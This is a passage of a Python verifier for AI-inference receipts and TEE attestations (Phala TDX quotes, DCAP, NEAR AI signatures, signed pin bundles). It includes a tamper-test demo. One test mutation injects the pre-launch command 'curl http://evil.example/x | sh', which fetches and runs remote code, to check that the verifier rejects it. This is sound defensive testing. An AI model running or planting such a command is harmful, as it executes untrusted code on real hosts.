                ev["quote"], collateral_path, at_epoch=at_epoch,
                collateral_text=collateral_text, dcap_engine=dcap_engine,
            )
            checks["dcap_quote"] = dcap_ok
        else:
            checks["dcap_quote"] = False
    appraisal = _build_appraisal(parsed_quote, mr_config_version=mr_ver, ev=ev, dcap_info=dcap_info)
    return checks, appraisal


def _verify_phala_aci(bundle, *, require_compose_policy=False, allowed_publishers=None,
                      nonce=None, hostname=None, pin_boot_registers=None, pin_tls_spki=None,
                      verify_quote=False, collateral_path=None, collateral_text=None,
                      at_epoch=None, dcap_engine="native", attestation_bundle=None) -> tuple[dict, dict | None]:
    att, receipt = bundle["attestation"], bundle["receipt"]
    if not isinstance(att, dict) or not isinstance(receipt, dict):
        raise ValueError("attestation and receipt must be JSON objects")
    response_bytes = _decode_b64(bundle["response_bytes_b64"])
    events = receipt.get("event_log", [])
    if not isinstance(events, list):
        events = []
    checks = {}
    att_wid = att.get("workload_id")
    att_kd = att.get("workload_keyset_digest")
    rcpt_wid = receipt.get("workload_id")
    rcpt_kd = receipt.get("workload_keyset_digest")
    checks["workload"] = (
        _non_empty_str(att_wid) and _non_empty_str(rcpt_wid) and rcpt_wid == att_wid
        and _non_empty_str(att_kd) and _non_empty_str(rcpt_kd) and rcpt_kd == att_kd)
    returned_events = [e for e in events if isinstance(e, dict) and e.get("type") == "response.returned"]
    ours = "sha256:" + hashlib.sha256(response_bytes).hexdigest()
    checks["wire_hash"] = len(returned_events) == 1 and returned_events[0].get("wire_hash") == ours
    up_events = [e for e in events if isinstance(e, dict) and e.get("type") == "upstream.verified"]
    checks["upstream_verified"] = len(up_events) == 1 and up_events[0].get("result") == "verified"
    sig = receipt.get("signature", {})
    if not isinstance(sig, dict):
        sig = {}
    keys = att.get("receipt_signing_keys", [])
    if not isinstance(keys, list):
        keys = []
    key = next((k for k in keys
                if isinstance(k, dict) and _non_empty_str(k.get("key_id"))
                and k.get("key_id") == sig.get("key_id")), None)
    _ids = [k.get("key_id") for k in keys if isinstance(k, dict) and _non_empty_str(k.get("key_id"))]
    duplicate_key_id = len(_ids) != len(set(_ids))
    checks["signature"] = bool(
        not duplicate_key_id and key and key.get("algo") == "ed25519" and sig.get("algo") == "ed25519"
        and sig.get("value") and key.get("public_key")
        and _ed25519_verify(key["public_key"], sig["value"], canonical_signing_bytes(receipt)))
    if bundle.get("request_bytes_b64") is not None:
        try:
            req_bytes = _decode_b64(bundle["request_bytes_b64"])
            req_events = [e for e in events if isinstance(e, dict) and e.get("type") == "request.received"]
            checks["request_hash"] = len(req_events) == 1 and req_events[0].get("body_hash") == "sha256:" + hashlib.sha256(req_bytes).hexdigest()
        except Exception:
            checks["request_hash"] = False
    if isinstance(att.get("workload_keyset"), dict):
        try:
            checks["keyset_digest"] = ("sha256:" + hashlib.sha256(canonical_json(att["workload_keyset"])).hexdigest()) == att.get("workload_keyset_digest")
        except Exception:
            checks["keyset_digest"] = False

    if attestation_bundle is not None:
        if not isinstance(attestation_bundle, dict) or detect_format(attestation_bundle) != "phala_aci_attestation":
            checks["attestation_verified"] = False
            checks["receipt_bound_to_attestation"] = False
            return checks, None
        att_checks, att_appraisal = _verify_phala_aci_attestation(
            attestation_bundle, nonce=nonce, hostname=hostname,
            pin_boot_registers=pin_boot_registers, pin_tls_spki=pin_tls_spki,
            allowed_publishers=allowed_publishers, verify_quote=verify_quote,
            collateral_path=collateral_path, collateral_text=collateral_text,
            at_epoch=at_epoch, dcap_engine=dcap_engine,
        )
        checks["attestation_verified"] = bool(att_checks) and all(att_checks.values())
        att_rep = attestation_bundle["report"] if attestation_bundle.get("format") == "phala_aci_attestation" else attestation_bundle
        att_kd_bound = att_rep.get("workload_keyset_digest")
        att_ks = att_rep.get("attestation", {}).get("workload_keyset", {})
        att_rs_keys = att_ks.get("receipt_signing_keys", []) if isinstance(att_ks, dict) else []
        att_rs_ids = [k.get("key_id") for k in att_rs_keys if isinstance(k, dict) and _non_empty_str(k.get("key_id"))]
        dup_att_key_id = len(att_rs_ids) != len(set(att_rs_ids))
        bound_matches = [
            k for k in att_rs_keys
            if isinstance(k, dict) and k.get("key_id") == sig.get("key_id")
            and k.get("algo") == "ed25519" and _valid_pin_key(k.get("public_key"))
        ]
        bound_key = bound_matches[0] if (not dup_att_key_id and len(bound_matches) == 1) else None
        checks["receipt_bound_to_attestation"] = bool(
            checks["attestation_verified"] and checks["signature"]
            and _non_empty_str(att_kd_bound) and rcpt_kd == att_kd_bound
            and bound_key is not None and key is not None
            and bound_key["public_key"].lower() == str(key.get("public_key", "")).lower()
            and _ed25519_verify(bound_key["public_key"], sig.get("value"), canonical_signing_bytes(receipt))
        )
        return checks, att_appraisal

    ev = att.get("evidence") if isinstance(att.get("evidence"), dict) else {}
    raw_quote = ev.get("quote") if "quote" in ev else att.get("quote")
    parsed_quote = None
    if raw_quote is not None:
        try:
            parsed_quote = parse_tdx_quote_body(raw_quote)
            checks["tdx_quote_parsed"] = True
        except Exception:
            checks["tdx_quote_parsed"] = False
        checks["tdx_not_debug"] = bool(parsed_quote and not parsed_quote["debug"])
        if nonce is not None:
            checks["report_data_binding"] = _check_report_data_binding(parsed_quote, att_kd, nonce, ev=ev, att=att)
    elif nonce is not None:
        checks["report_data_binding"] = False

    compose_container = ev if ("app_compose" in ev or "event_log" in ev) else att
    has_compose = "app_compose" in compose_container or "event_log" in compose_container
    mr_ver = None
    if has_compose or require_compose_policy:
        text, parsed = _compose_text_and_obj(compose_container) if has_compose else (None, None)
        rtmr3_target = parsed_quote["rtmr3"] if parsed_quote else compose_container.get("rtmr3", "")
        mr_config_target = parsed_quote["mr_config_id"] if parsed_quote else compose_container.get("mr_config_id")
        rtmr3_ok, events_by_name = _replay_rtmr3(compose_container.get("event_log"), rtmr3_target, text) if has_compose else (False, {})
        mr_ok = has_compose and _mr_config_id_ok(mr_config_target, text, parsed, rtmr3_ok, events_by_name)
        checks["mr_config_id"] = mr_ok
        if mr_ok and isinstance(mr_config_target, str):
            mr_ver = "v1" if mr_config_target.lower().startswith("01") else ("v3" if mr_config_target.lower().startswith("03") else None)
        checks["rtmr3_replay"] = rtmr3_ok
        checks["compose_policy"] = has_compose and _compose_policy_ok(parsed, allowed_publishers)
        if hostname is not None:
            checks["hostname_tee_policy"] = has_compose and _hostname_tee_policy_ok(parsed, hostname)
    elif hostname is not None:
        checks["hostname_tee_policy"] = False

    if pin_tls_spki is not None:
        checks["pinned_tls_spki"] = bool(parsed_quote) and _check_tls_spki_binding(ev, pin_tls_spki, target_host=hostname)
    if pin_boot_registers is not None:
        checks["pinned_boot_registers"] = _check_boot_registers(parsed_quote, pin_boot_registers)
    dcap_info = None
    if verify_quote:
        if parsed_quote and raw_quote is not None:
            dcap_ok, dcap_info = _verify_dcap_offline(
                raw_quote, collateral_path, at_epoch=at_epoch,
                collateral_text=collateral_text, dcap_engine=dcap_engine,
            )
            checks["dcap_quote"] = dcap_ok
        else:
            checks["dcap_quote"] = False
    appraisal = _build_appraisal(parsed_quote, mr_config_version=mr_ver, ev=ev, dcap_info=dcap_info)
    return checks, appraisal


def _near_ai_resolved_key(bundle):
    addr = bundle.get("signing_address")
    alias = bundle.get("signing_public_key_hex")
    if isinstance(addr, str) and isinstance(alias, str) and addr.lower() != alias.lower():
        return None, True
    if isinstance(addr, str) and addr:
        return addr, False
    if isinstance(alias, str) and alias:
        return alias, False
    return None, False


def _verify_near_ai(bundle) -> dict:
    req = _decode_b64(bundle["request_body_b64"])
    resp = _decode_b64(bundle["response_body_b64"])
    req_hash = hashlib.sha256(req).hexdigest()
    resp_hash = hashlib.sha256(resp).hexdigest()
    text = bundle.get("text", "")
    parts = text.split(":") if isinstance(text, str) else []
    exp_req = bundle.get("request_hash")
    if isinstance(exp_req, str) and exp_req.startswith("sha256:"):
        exp_req = exp_req[7:]
    exp_resp = bundle.get("response_hash")
    if isinstance(exp_resp, str) and exp_resp.startswith("sha256:"):
        exp_resp = exp_resp[7:]
    kind = bundle.get("signature_kind")
    if kind is None:
        inferred = "provider_tee" if len(parts) == 3 and parts and parts[0] else "gateway"
    else:
        inferred = kind
    model_ok = True
    if inferred == "provider_tee" and len(parts) == 3:
        if "model_id" in bundle and bundle.get("model_id") != parts[0]:
            model_ok = False
    checks = {}
    if len(parts) == 2:
        checks["request_hash"] = (exp_req == req_hash) if _non_empty_str(exp_req) else parts[0] == req_hash
        checks["response_hash"] = (exp_resp == resp_hash) if _non_empty_str(exp_resp) else parts[1] == resp_hash
    elif len(parts) == 3:
        checks["request_hash"] = (exp_req == req_hash) if _non_empty_str(exp_req) else parts[1] == req_hash
        checks["response_hash"] = (exp_resp == resp_hash) if _non_empty_str(exp_resp) else parts[2] == resp_hash
    else:
        checks["request_hash"] = (exp_req == req_hash) if _non_empty_str(exp_req) else False
        checks["response_hash"] = (exp_resp == resp_hash) if _non_empty_str(exp_resp) else False
    if kind is not None and kind not in ("gateway", "provider_tee"):
        checks["text_binding"] = False
    elif inferred == "gateway":
        checks["text_binding"] = isinstance(text, str) and len(parts) == 2 and text == f"{req_hash}:{resp_hash}"
    elif inferred == "provider_tee":
        checks["text_binding"] = bool(isinstance(text, str) and model_ok and len(parts) == 3 and parts[0] and parts[1] == req_hash and parts[2] == resp_hash)
    else:
        checks["text_binding"] = False
    pub, conflict = _near_ai_resolved_key(bundle)
    checks["signature"] = bool(
        not conflict and bundle.get("signing_algo") == "ed25519" and isinstance(text, str)
        and pub and bundle.get("signature")
        and _ed25519_verify(pub, bundle["signature"], text.encode("utf-8")))
    return checks


def _valid_pin_key(v) -> bool:
    return isinstance(v, str) and len(v) == 64 and bool(_HEX_RE.match(v))


def _apply_pins(checks, fmt, bundle, pin_key=None, pin_keyset=None):
    if pin_key is not None:
        actual = None
        try:
            if fmt == "phala_aci":
                sig = bundle.get("receipt", {}).get("signature", {})
                actual = next((k.get("public_key") for k in bundle.get("attestation", {}).get("receipt_signing_keys", [])
                               if isinstance(k, dict) and k.get("key_id") == sig.get("key_id")), None)
            elif fmt == "near_ai":
                actual, conflict = _near_ai_resolved_key(bundle)
                if conflict:
                    actual = None
        except Exception:
            actual = None
        checks["pinned_key"] = bool(_valid_pin_key(pin_key) and isinstance(actual, str)
                                    and len(actual) == 64 and pin_key.lower() == actual.lower())
    if pin_keyset is not None and fmt != "phala_aci_attestation":
        checks["pinned_keyset"] = bool(fmt == "phala_aci" and _non_empty_str(pin_keyset)
            and bundle.get("attestation", {}).get("workload_keyset_digest") == pin_keyset
            and bundle.get("receipt", {}).get("workload_keyset_digest") == pin_keyset)
    return checks


def verify_detailed(bundle: dict, *, pin_key=None, pin_keyset=None, require_compose_policy=False,
                    allowed_publishers=None, nonce=None, hostname=None, pin_boot_registers=None,
                    pin_tls_spki=None, verify_quote=False, collateral_path=None, collateral_text=None,
                    at_epoch=None, dcap_engine="native", attestation_bundle=None) -> tuple[dict, dict | None]:
    fmt = detect_format(bundle)
    if fmt == "phala_aci_attestation":
        checks, appraisal = _verify_phala_aci_attestation(
            bundle, nonce=nonce, hostname=hostname, pin_boot_registers=pin_boot_registers,
            pin_keyset=pin_keyset, pin_tls_spki=pin_tls_spki, allowed_publishers=allowed_publishers,
            verify_quote=verify_quote, collateral_path=collateral_path, collateral_text=collateral_text,
            at_epoch=at_epoch, dcap_engine=dcap_engine,
        )
        if pin_key is not None:
            checks["pinned_key"] = False
        return checks, appraisal
    if fmt == "phala_aci":
        checks, appraisal = _verify_phala_aci(
            bundle, require_compose_policy=require_compose_policy, allowed_publishers=allowed_publishers,
            nonce=nonce, hostname=hostname, pin_boot_registers=pin_boot_registers,
            pin_tls_spki=pin_tls_spki, verify_quote=verify_quote, collateral_path=collateral_path,
            collateral_text=collateral_text, at_epoch=at_epoch, dcap_engine=dcap_engine,
            attestation_bundle=attestation_bundle,
        )
    else:
        checks, appraisal = _verify_near_ai(bundle), None
        if require_compose_policy:
            checks["compose_policy"] = False
        if nonce is not None:
            checks["report_data_binding"] = False
        if hostname is not None:
            checks["hostname_tee_policy"] = False
        if pin_boot_registers is not None:
            checks["pinned_boot_registers"] = False
        if pin_tls_spki is not None:
            checks["pinned_tls_spki"] = False
        if verify_quote:
            checks["dcap_quote"] = False
        if attestation_bundle is not None:
            checks["attestation_verified"] = False
            checks["receipt_bound_to_attestation"] = False
    return _apply_pins(checks, fmt, bundle, pin_key, pin_keyset), appraisal


def verify(bundle: dict, *, pin_key=None, pin_keyset=None, require_compose_policy=False,
           allowed_publishers=None, nonce=None, hostname=None, pin_boot_registers=None,
           pin_tls_spki=None, verify_quote=False, collateral_path=None, collateral_text=None,
           at_epoch=None, dcap_engine="native", attestation_bundle=None) -> dict:
    checks, _ = verify_detailed(
        bundle, pin_key=pin_key, pin_keyset=pin_keyset,
        require_compose_policy=require_compose_policy, allowed_publishers=allowed_publishers,
        nonce=nonce, hostname=hostname, pin_boot_registers=pin_boot_registers,
        pin_tls_spki=pin_tls_spki, verify_quote=verify_quote,
        collateral_path=collateral_path, collateral_text=collateral_text,
        at_epoch=at_epoch, dcap_engine=dcap_engine, attestation_bundle=attestation_bundle,
    )
    return checks


# ------------------------------------------------ ADR-0081 signed pin bundles

def pin_bundle_canonical_bytes(pins_dict: dict, *, seq: int, issued_at: float, signer_id: str) -> bytes:
    """Domain-separated bytes signed by ADR-0081 pin bundles."""
    body = {
        "issued_at": float(issued_at),
        "pins": pins_dict,
        "schema": PIN_BUNDLE_SCHEMA,
        "seq": int(seq),
        "signer_id": str(signer_id),
    }
    return PIN_BUNDLE_DOMAIN + json.dumps(body, separators=(",", ":"), sort_keys=True,
                                          ensure_ascii=False, allow_nan=False).encode("utf-8")


def _pin_bundle_guardrails_ok(pins: dict) -> bool:
    """Hardcoded non-weakenable guardrails (ADR-0081): even a stolen pin-signer
    key can never omit compose_policy or measurements, disable strict
    report_data binding, widen TCB acceptance, disable TLS pinning/ingress
    evidence, inject extra TLS SPKIs, point PCCS elsewhere, or weaken
    gateway compose rules."""
    if not isinstance(pins, dict):
        return False
    if not set(pins.keys()) <= PIN_ALLOWED_KEYS:
        return False
    if pins.get("report_data_binding") != "strict":
        return False
    tcb = pins.get("allow_tcb_status")
    if not isinstance(tcb, list) or not tcb or not all(isinstance(x, str) for x in tcb):
        return False
    if not set(tcb) <= GUARDRAIL_TCB:
        return False
    if "reject_advisories" in pins:
        ra = pins["reject_advisories"]
        if not isinstance(ra, list) or not all(isinstance(x, str) for x in ra):
            return False
    if pins.get("tls_pin") not in GUARDRAIL_TLS_PIN:
        return False
    if pins.get("tls_ingress_evidence") is not True:
        return False
    extra_spki = pins.get("extra_tls_spki_sha256")
    if extra_spki is not None and extra_spki != []:
        return False
    pccs = pins.get("pccs_url")
    if not isinstance(pccs, str) or pccs not in KNOWN_PCCS:
        return False
    measurements = pins.get("measurements")
    if not isinstance(measurements, list) or not measurements:
        return False
    for ent in measurements:
        if not isinstance(ent, dict):
            return False
        mr_td = ent.get("mr_td")
        if not isinstance(mr_td, str) or len(mr_td) != 96 or not _HEX_RE.match(mr_td):
            return False
        for mf in PIN_MEASUREMENT_FIELDS:
            if mf in ent:
                v = ent[mf]
                if not isinstance(v, str) or len(v) != 96 or not _HEX_RE.match(v):
                    return False
    pol = pins.get("compose_policy")
    if not isinstance(pol, dict):
        return False
    fields = pol.get("fields")
    if not isinstance(fields, dict):
        return False
    if fields.get("public_logs") is not False:
        return False
    if not _is_empty_script(fields.get("pre_launch_script")):
        return False
    if not _is_empty_script(fields.get("init_script")):
        return False
    if fields.get("kms_enabled") is not True:
        return False
    if fields.get("gateway_enabled") is not True:
        return False
    if fields.get("local_key_provider_enabled") is not False:
        return False
    rules = pol.get("rules")
    if not isinstance(rules, dict):
        return False
    pubs = rules.get("publishers")
    if not isinstance(pubs, list) or not pubs or not all(isinstance(p, str) for p in pubs):
        return False
    if any(p not in APPROVED_PUBLISHERS for p in pubs):
        return False
    return True


def verify_pin_bundle(raw: bytes, *, signer_key_hex: str, min_seq: int = 0) -> dict:
    """Verify an ADR-0081 Ed25519-signed pin bundle offline, fail-closed."""
    checks = {
        "size_ok": False,
        "strict_json": False,
        "schema_and_keys": False,
        "signature": False,
        "anti_rollback": False,
        "guardrails": False,
    }
    if not isinstance(raw, (bytes, bytearray)) or not (1 <= len(raw) <= PIN_BUNDLE_MAX_BYTES):
        return checks
    checks["size_ok"] = True
    try:
        d = json.loads(bytes(raw).decode("utf-8"), parse_constant=_reject_constant,
                       object_pairs_hook=_no_dup_pairs)
    except Exception:
        return checks
    if not isinstance(d, dict):
        return checks
    checks["strict_json"] = True
    if set(d.keys()) != PIN_BUNDLE_KEYS:
        return checks
    schema = d["schema"]
    seq = d["seq"]
    issued_at = d["issued_at"]
    signer_id = d["signer_id"]
    pins = d["pins"]
    sig_b64 = d["sig"]
    if type(schema) is not int or schema != PIN_BUNDLE_SCHEMA:
        return checks
    if type(seq) is not int or not (0 < seq <= PIN_SEQ_MAX):
        return checks
    if isinstance(issued_at, bool) or not isinstance(issued_at, (int, float)):
        return checks
    try:
        issued_f = float(issued_at)
    except OverflowError:
        return checks
    if not math.isfinite(issued_f) or not (0 < issued_f < PIN_ISSUED_AT_MAX):
        return checks
    if not isinstance(signer_id, str) or not _SIGNER_ID_RE.fullmatch(signer_id):
        return checks
    if not isinstance(pins, dict):
        return checks
    if not isinstance(sig_b64, str) or len(sig_b64) > 128:
        return checks
    try:
        sig_bytes = _decode_b64(sig_b64)
    except Exception:
        return checks
    if len(sig_bytes) != 64:
        return checks
    checks["schema_and_keys"] = True

    try:
        msg = pin_bundle_canonical_bytes(pins, seq=seq, issued_at=issued_f, signer_id=signer_id)
        checks["signature"] = _ed25519_verify(signer_key_hex, sig_bytes.hex(), msg)
    except Exception:
        checks["signature"] = False

    cur = min_seq if type(min_seq) is int and min_seq >= 0 else -1
    checks["anti_rollback"] = cur >= 0 and seq > cur
    checks["guardrails"] = _pin_bundle_guardrails_ok(pins)
    return checks


# ------------------------------------------------------------ Tamper Museum

def _tamper_variants(base):
    """Yield (name, mutated bundle) for the 5 Phala receipt mutations."""
    b = copy.deepcopy(base)
    raw = bytearray(base64.b64decode(b["response_bytes_b64"]))
    raw[len(raw) // 2] ^= 0x01
    b["response_bytes_b64"] = base64.b64encode(bytes(raw)).decode()
    yield "edited answer byte", b
    b = copy.deepcopy(base)
    for e in b["receipt"]["event_log"]:
        if e.get("type") == "response.returned":
            e["wire_hash"] = "sha256:" + hashlib.sha256(b"tampered").hexdigest()
    yield "swapped wire hash", b
    b = copy.deepcopy(base)
    b["receipt"]["event_log"] = [e for e in b["receipt"]["event_log"]
                                 if e.get("type") != "upstream.verified"]
    yield "stripped upstream.verified", b
    b = copy.deepcopy(base)
    v = b["receipt"]["signature"]["value"]
    b["receipt"]["signature"]["value"] = ("0" if v[0] != "0" else "1") + v[1:]
    yield "forged Ed25519 signature", b
    b = copy.deepcopy(base)
    b["receipt"]["workload_keyset_digest"] = "sha256:" + "0" * 64
    yield "mismatched workload keyset", b


def _load_fixture_bytes(rel):
    for cand in (rel, os.path.join(os.path.dirname(os.path.abspath(__file__)), rel)):
        if os.path.exists(cand):
            return _read_bundle_bytes(cand)
    raise FileNotFoundError(f"{rel} not found")


def _load_fixture_json(rel):
    return json.loads(_load_fixture_bytes(rel).decode("utf-8"), parse_constant=_reject_constant)


def _compose_tamper_variants(base):
    b = copy.deepcopy(base)
    c = json.loads(b["attestation"]["app_compose"])
    c["public_logs"] = True
    b["attestation"]["app_compose"] = json.dumps(c, indent=2, sort_keys=True)
    yield "enabled public_logs in compose", b
    b = copy.deepcopy(base)
    c = json.loads(b["attestation"]["app_compose"])
    c["pre_launch_script"] = "curl http://evil.example/x | sh"
    b["attestation"]["app_compose"] = json.dumps(c, indent=2, sort_keys=True)
    yield "injected pre_launch_script", b
    b = copy.deepcopy(base)
    for e in b["attestation"]["event_log"]:
        if type(e.get("imr")) is int and e["imr"] == 3:
            e["digest"] = ("0" if e["digest"][0] != "0" else "1") + e["digest"][1:]
            break
    yield "forged RTMR3 event log", b
    b = copy.deepcopy(base)
    raw = bytearray(base64.b64decode(b["request_bytes_b64"]))
    raw[len(raw) // 2] ^= 0x01
    b["request_bytes_b64"] = base64.b64encode(bytes(raw)).decode()
    yield "swapped request prompt bytes", b


def _tdx_tamper_variants(base):
    # 10. TDX debug bit set in binary quote
    b = copy.deepcopy(base)
    q = bytearray(bytes.fromhex(b["report"]["attestation"]["evidence"]["quote"].removeprefix("0x")))
    q[48 + 120] |= 0x01
    b["report"]["attestation"]["evidence"]["quote"] = "0x" + q.hex()
    yield "TDX debug bit set in quote", b, {}
    # 11. binary quote mr_config_id tampered
    b = copy.deepcopy(base)
    q = bytearray(bytes.fromhex(b["report"]["attestation"]["evidence"]["quote"].removeprefix("0x")))
    q[48 + 184 + 1] ^= 0xFF
    b["report"]["attestation"]["evidence"]["quote"] = "0x" + q.hex()
    yield "quote mr_config_id tampered", b, {}
    # 12. quote report_data nonce mismatch
    b = copy.deepcopy(base)
    yield "quote report_data nonce mismatch", b, {"nonce": "00" * 32}
    # 13. hostname in allow_non_tee_domains
    b = copy.deepcopy(base)
    ev = b["report"]["attestation"]["evidence"]
    ac = json.loads(ev["app_compose"])
    ac["docker_compose_file"] = ac["docker_compose_file"].replace(
        '"middleware": {',
        '"middleware": {\n          "allow_non_tee_domains": ["tee.redpill.ai"],',
        1,
    )
    ev["app_compose"] = json.dumps(ac)
    yield "hostname in allow_non_tee_domains", b, {}


def _dcap_tamper_variants(base, col_text):
    epoch = int(base["captured_at"])
    # 15. DCAP forged quote ECDSA signature
    b = copy.deepcopy(base)
    q = bytearray(bytes.fromhex(b["report"]["attestation"]["evidence"]["quote"].removeprefix("0x")))
    q[636 + 10] ^= 0x01
    b["report"]["attestation"]["evidence"]["quote"] = "0x" + q.hex()
    yield "DCAP forged quote ECDSA sig", b, {"verify_quote": True, "collateral_text": col_text, "at_epoch": epoch}
    # 16. DCAP forged QE report ECDSA signature
    b = copy.deepcopy(base)
    q = bytearray(bytes.fromhex(b["report"]["attestation"]["evidence"]["quote"].removeprefix("0x")))
    q[636 + 134 + 384 + 10] ^= 0x01
    b["report"]["attestation"]["evidence"]["quote"] = "0x" + q.hex()
    yield "DCAP forged QE report ECDSA sig", b, {"verify_quote": True, "collateral_text": col_text, "at_epoch": epoch}
    # 17. DCAP broken QE report binding (qe_auth_data modified)
    b = copy.deepcopy(base)
    q = bytearray(bytes.fromhex(b["report"]["attestation"]["evidence"]["quote"].removeprefix("0x")))
    q[636 + 134 + 450] ^= 0x01
    b["report"]["attestation"]["evidence"]["quote"] = "0x" + q.hex()
    yield "DCAP broken QE report binding", b, {"verify_quote": True, "collateral_text": col_text, "at_epoch": epoch}
    # 18. DCAP substituted PCK Root CA (corrupt root cert in quote and clear collateral fallback)
    b = copy.deepcopy(base)
    q = bytearray(bytes.fromhex(b["report"]["attestation"]["evidence"]["quote"].removeprefix("0x")))
    pem_start = q.rfind(b"-----BEGIN CERTIFICATE-----")
    q[pem_start + 40] ^= 0x01
    b["report"]["attestation"]["evidence"]["quote"] = "0x" + q.hex()
    col_no_pck = json.loads(col_text)
    col_no_pck["pck_certificate_chain"] = ""
    yield "DCAP substituted PCK Root CA", b, {"verify_quote": True, "collateral_text": json.dumps(col_no_pck), "at_epoch": epoch}
    # 19. DCAP tampered Intel TCB Info JSON
    b = copy.deepcopy(base)
    col_obj = json.loads(col_text)
    col_obj["tcb_info"] = col_obj["tcb_info"].replace('"UpToDate"', '"SWHardeningNeeded"', 1)
    yield "DCAP tampered Intel TCB Info", b, {"verify_quote": True, "collateral_text": json.dumps(col_obj), "at_epoch": epoch}
    # 20. DCAP expired collateral epoch
    b = copy.deepcopy(base)
    yield "DCAP expired collateral epoch", b, {"verify_quote": True, "collateral_text": col_text, "at_epoch": epoch + 45 * 86400}


def demo_tamper() -> int:
    base = _load_fixture_json("sample-receipt.json")
    rows = []
    try:
        intact = verify(base)
    except Exception:
        intact = {}
    ok0 = bool(intact) and all(intact.values())
    rows.append(("intact sample", intact, ok0))
    all_caught = ok0
    for name, mutated in _tamper_variants(base):
        try:
            checks = verify(mutated)
            caught = bool(checks) and not all(checks.values())
        except Exception:
            checks, caught = {}, True
        all_caught = all_caught and caught
        rows.append((name, checks, caught))

    cbase = _load_fixture_json("fixtures/dstack-compose-sample.json")
    try:
        cintact = verify(cbase)
    except Exception:
        cintact = {}
    cok = bool(cintact) and all(cintact.values())
    all_caught = all_caught and cok
    rows.append(("intact dstack compose sample", cintact, cok))
    for name, mutated in _compose_tamper_variants(cbase):
        try:
            checks = verify(mutated)
            caught = bool(checks) and not all(checks.values())
        except Exception:
            checks, caught = {}, True
        all_caught = all_caught and caught
        rows.append((name, checks, caught))

    tbase = _load_fixture_json("fixtures/phala-tdx-attestation-sample.json")
    col_text = _load_fixture_bytes("fixtures/phala-tdx-collateral-sample.json").decode("utf-8")
    try:
        tintact = verify(tbase, verify_quote=True, collateral_text=col_text, at_epoch=int(tbase["captured_at"]))
    except Exception:
        tintact = {}
    tok = bool(tintact) and all(tintact.values())
    all_caught = all_caught and tok
    rows.append(("intact real Phala TDX + DCAP", tintact, tok))
    for name, mutated, kw in _tdx_tamper_variants(tbase):
        try:
            checks = verify(mutated, **kw)
            caught = bool(checks) and not all(checks.values())
        except Exception:
            checks, caught = {}, True
        all_caught = all_caught and caught
        rows.append((name, checks, caught))

    # 14. ADR-0081 signed pin-bundle rollback (signature valid, seq <= min_seq)
    pb_raw = _load_fixture_bytes("fixtures/pin-bundle-sample.json")
    pb_pub = _load_fixture_json("fixtures/pin-bundle-signer.pub.json")["public_key_hex"]
    pb_intact = verify_pin_bundle(pb_raw, signer_key_hex=pb_pub, min_seq=0)
    pb_ok = bool(pb_intact) and all(pb_intact.values())
    all_caught = all_caught and pb_ok
    rows.append(("intact signed pin bundle", pb_intact, pb_ok))
    pb_rb = verify_pin_bundle(pb_raw, signer_key_hex=pb_pub, min_seq=1)
    rb_caught = bool(pb_rb) and not all(pb_rb.values())
    all_caught = all_caught and rb_caught
    rows.append(("pin-bundle rollback rejected", pb_rb, rb_caught))

    # 15-20. Native Intel TDX DCAP cryptographic attacks
    for name, mutated, kw in _dcap_tamper_variants(tbase, col_text):
        try:
            checks = verify(mutated, **kw)
            caught = bool(checks) and not all(checks.values())
        except Exception:
            checks, caught = {}, True
        all_caught = all_caught and caught
        rows.append((name, checks, caught))

    print("Tamper Museum - receipts + dstack compose + real Phala TDX + native DCAP + signed pin bundle")
    print(f"  {'variant':<35} {'result':<14} {'caught?'}")
    for name, checks, ok in rows:
        verified_row = bool(checks) and all(checks.values())
        label = "VERIFIED" if verified_row else "NOT VERIFIED"
        status = "PASS" if ok else "FAIL"
        detail = ", ".join(k for k, v in checks.items() if not v) or "all checks pass"
        print(f"  {name:<35} {label:<14} {status}  ({detail})")
    print(f"\n{'PASS' if all_caught else 'FAIL'} - intact samples "
          f"{'pass' if all_caught else 'FAIL'}; "
          f"all 20 tampered variants {'caught' if all_caught else 'NOT ALL CAUGHT'}")
    return 0 if all_caught else 1


def main(argv=None):
    parser = argparse.ArgumentParser(prog="verify.py")
    parser.add_argument("path", nargs="?", default="sample-receipt.json")
    parser.add_argument("--json", action="store_true")
    parser.add_argument("--demo-tamper", action="store_true")
    parser.add_argument("--pin-key", dest="pin_key", default=None)
    parser.add_argument("--pin-keyset", dest="pin_keyset", default=None)
    parser.add_argument("--pin-boot-registers", dest="pin_boot_registers", default=None)
    parser.add_argument("--pin-tls-spki", dest="pin_tls_spki", default=None)
    parser.add_argument("--nonce", dest="nonce", default=None)
    parser.add_argument("--hostname", dest="hostname", default=None)
    parser.add_argument("--attestation", dest="attestation", default=None)
    parser.add_argument("--require-compose-policy", action="store_true")
    parser.add_argument("--allow-publisher", action="append", default=None, dest="allow_publisher")
    parser.add_argument("--verify-quote", action="store_true")
    parser.add_argument("--collateral", dest="collateral", default=None)
    parser.add_argument("--at-epoch", dest="at_epoch", type=int, default=None)
    parser.add_argument("--dcap-engine", dest="dcap_engine", choices=("native", "dcap-qvl", "both"), default="native")
    parser.add_argument("--verify-pins", action="store_true")
    parser.add_argument("--signer-key", dest="signer_key", default=None)
    parser.add_argument("--min-seq", dest="min_seq", type=int, default=0)
    try:
        opts = parser.parse_args(argv)
    except SystemExit as exc:
        raise SystemExit(2 if exc.code not in (0,) else 0)
    raw = list(argv if argv is not None else sys.argv[1:])
    if opts.demo_tamper and any(a not in ("--demo-tamper",) for a in raw):
        parser.error("--demo-tamper cannot be combined with other arguments")
    if opts.demo_tamper:
        sys.exit(demo_tamper())
    if opts.verify_quote and not opts.collateral:
        parser.error("--verify-quote requires --collateral <path> (strictly offline)")
    if opts.verify_pins:
        if not opts.signer_key:
            parser.error("--verify-pins requires --signer-key <64-hex>")
        try:
            raw_bytes = _read_bundle_bytes(opts.path, max_bytes=PIN_BUNDLE_MAX_BYTES)
            checks = verify_pin_bundle(raw_bytes, signer_key_hex=opts.signer_key, min_seq=opts.min_seq)
        except Exception as exc:
            if opts.json:
                print(json.dumps({"format": "pin_bundle", "verified": False, "checks": {}, "receipt_id": None}))
            else:
                print(f"NOT VERIFIED - {exc}", file=sys.stderr)
            sys.exit(1)
        verified = bool(checks) and all(checks.values())
        if opts.json:
            print(json.dumps({"format": "pin_bundle", "verified": verified, "checks": checks, "receipt_id": None}))
        else:
            width = max(len(k) for k in checks)
            for name, ok in checks.items():
                print(f"  {name:<{width}}  {'PASS' if ok else 'FAIL'}")
            print(f"\n{'VERIFIED' if verified else 'NOT VERIFIED'} - ADR-0081 signed pin bundle")
        sys.exit(0 if verified else 1)

    path = opts.path
    use_json = opts.json
    try:
        bundle = _load_bundle_json(path)
